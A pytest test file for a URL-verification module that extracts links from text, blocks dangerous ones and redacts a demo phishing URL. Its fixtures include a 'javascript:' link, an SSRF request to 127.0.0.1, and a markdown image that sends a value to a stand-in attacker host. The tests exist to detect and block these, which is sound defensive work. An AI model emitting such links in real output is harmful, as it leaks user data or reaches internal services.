import sys
from pathlib import Path
from types import SimpleNamespace

import pytest

sys.path.insert(0, str(Path(__file__).parents[1] / "gateway"))

from app.modules.url_verifier.extractor import check_local_rules, extract_urls
from app.modules.url_verifier.providers import MockThreatIntelProvider
from app.modules.url_verifier.service import URLVerifierService
from app.schemas.policy import URLVerifierPolicy

POLICY = SimpleNamespace(allowed_domains=["example.com"], denied_domains=[])


def test_extracts_plain_markdown_image_and_html_urls():
    text = '[safe](https://example.com/a) ![image](https://evil.test/i.png) <a href="https://other.test/x">x</a>'
    items = extract_urls(text)
    assert [item.kind for item in items] == ["markdown_link", "markdown_image", "html"]
    assert items[0].normalized == "https://example.com/a"


def test_local_rules_block_dangerous_scheme_ssrf_and_exfiltration():
    items = extract_urls(
        "[x](javascript:alert(1)) http://127.0.0.1:8000/x "
        "![leak](https://attacker.test/collect?value=demo)"
    )
    results = [check_local_rules(item, POLICY) for item in items]
    assert results[0].reason == "dangerous_scheme"
    assert results[1].reason == "ssrf_private_ip"
    assert results[2].reason == "markdown_image_exfiltration"


@pytest.mark.asyncio
async def test_mock_provider_is_deterministic():
    provider = MockThreatIntelProvider()
    result = await provider.check_batch(
        [
            "https://phishing.demo.local/login",
            "https://example.com/ok",
        ]
    )
    assert result["https://phishing.demo.local/login"].verdict == "malicious"
    assert result["https://example.com/ok"].verdict == "safe"


@pytest.mark.asyncio
async def test_service_redacts_malicious_demo_url():
    class Context:
        policy = SimpleNamespace(
            url_verifier=URLVerifierPolicy(enabled=True, action="redact")
        )

    text = "Read http://phishing.demo.local/login"
    sanitized, decisions = await URLVerifierService().verify_and_sanitize(
        text, Context()
    )
    assert "[BLOCKED_MALICIOUS_URL:" in sanitized
    assert decisions and decisions[0].action == "mask"
